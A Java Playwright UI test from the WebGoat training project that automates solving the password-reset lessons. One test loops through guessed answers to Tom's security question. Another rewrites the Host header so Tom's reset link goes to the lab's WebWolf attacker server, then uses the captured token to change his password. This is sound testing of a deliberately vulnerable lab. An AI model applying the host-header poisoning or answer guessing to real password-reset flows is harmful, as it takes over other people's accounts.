/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.playwright.webgoat.lessons;

import static com.microsoft.playwright.assertions.PlaywrightAssertions.assertThat;
import static org.assertj.core.api.Assertions.assertThat;

import com.microsoft.playwright.Browser;
import com.microsoft.playwright.Locator;
import com.microsoft.playwright.Route;
import java.net.URI;
import java.util.HashMap;
import java.util.regex.Pattern;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.playwright.webgoat.PlaywrightTest;
import org.owasp.webgoat.playwright.webgoat.helpers.Authentication;
import org.owasp.webgoat.playwright.webgoat.pages.lessons.AssignmentPage;
import org.owasp.webgoat.playwright.webgoat.helpers.Navigation;

class PasswordResetLessonUITest extends PlaywrightTest {

  private AssignmentPage lesson;

  @BeforeEach
  void openLesson(Browser browser) {
    lesson = new AssignmentPage(Authentication.sylvester(browser));
    lesson.openReset("PasswordReset");
  }

  @AfterEach
  void noPageErrors() {
    lesson.assertNoPageErrors();
  }

  private static final String TOM = "tom@webgoat-cloud.org";

  @Test
  @DisplayName("the new password arrives in the mailbox")
  void readPasswordInMailbox() {
    var email = Authentication.getSylvester().name() + "@webgoat.org";
    lesson.goToPage(2);
    logIn(email, "wrong");
    assertThat(lesson.feedback().first()).isVisible();
    lesson.assertNotSolved(2);

    lesson.getVisibleLessonPage().getByText("Forgot your password?").first().click();
    assertThat(lesson.field("password")).hasCount(0);
    lesson.field("emailReset").fill(email);
    lesson
        .getPage()
        .waitForResponse("**/simple-mail/reset", () -> lesson.button("Continue").click());
    var password =
        Pattern.compile("new password is: (\\w+)")
            .matcher(lesson.readMail("Simple e-mail assignment"));
    assertThat(password.find()).isTrue();

    lesson.getVisibleLessonPage().locator("a:visible", withText("Account Access")).click();
    logIn(email, password.group(1));

    lesson.assertSolved(2);
  }

  @Test
  @DisplayName("the answer to the security question can be guessed")
  void guessAnswer() {
    lesson.goToPage(4);
    lesson.field("username").fill("tom");
    for (var color : new String[] {"red", "green", "purple"}) {
      lesson.assertNotSolved(4);
      lesson.field("securityQuestion").fill(color);
      lesson
          .getPage()
          .waitForResponse("**/PasswordReset/questions", () -> lesson.button("Submit").click());
    }

    lesson.assertSolved(4);
  }

  @Test
  @DisplayName("the page explains why two questions are not safe")
  void checkQuestions() {
    lesson.goToPage(5);
    lesson.field("question").selectOption("What is your favorite animal?");
    lesson.button("check").click();
    assertThat(lesson.output().or(lesson.feedback()).first()).containsText("social media");
    lesson.assertNotSolved(5);

    lesson.field("question").selectOption("In what city were you born?");
    lesson.button("check").click();

    lesson.assertSolved(5);
  }

  @Test
  @DisplayName("a changed host header sends the reset link of Tom to WebWolf")
  void stealResetLink() throws Exception {
    lesson.goToPage(6);
    logIn(TOM, "new-password");
    assertThat(lesson.feedback().first()).isVisible();
    lesson.assertNotSolved(6);

    lesson.getVisibleLessonPage().getByText("Forgot your password?").first().click();
    // A browser does not let a script change the host, so this plays the role of the proxy.
    var url = "**/create-password-reset-link";
    var proxy = lesson
        .getPage()
        .route(
            url,
            route -> {
              var headers = new HashMap<>(route.request().allHeaders());
              headers.keySet().removeIf(name -> name.startsWith(":"));
              headers.put("host", URI.create(webWolfURL("")).getAuthority());
              var response = route.fetch(new Route.FetchOptions().setHeaders(headers));
              route.fulfill(new Route.FulfillOptions().setResponse(response));
            });
    lesson.field("email").fill(TOM);
    try (proxy) {
      lesson.getPage().waitForResponse(url, () -> lesson.button("Continue").click());
    }

    var other = lesson.getPage().context().newPage();
    Navigation.navigate(other, webWolfURL("requests"));
    var links =
        Pattern.compile("reset-password/([0-9a-f-]{36})")
            .matcher(other.locator("body").textContent());
    String link = null;
    while (links.find()) {
      link = links.group(1);
    }
    assertThat(link).as("reset link in WebWolf").isNotNull();

    Navigation.navigate(other, webGoatUrl("PasswordReset/reset/reset-password/" + link));
    other.locator("#password").fill("new-password");
    other.getByText("Save").click();
    assertThat(other.locator("body")).containsText("Password changed successfully");
    other.close();

    lesson.getVisibleLessonPage().locator("a:visible", withText("Account Access")).click();
    logIn(TOM, "new-password");

    lesson.assertSolved(6);
  }

  private Locator.LocatorOptions withText(String text) {
    return new Locator.LocatorOptions().setHasText(text);
  }

  private void logIn(String email, String password) {
    lesson.field("email").fill(email);
    lesson.field("password").fill(password);
    lesson.button("Access").click();
  }
}
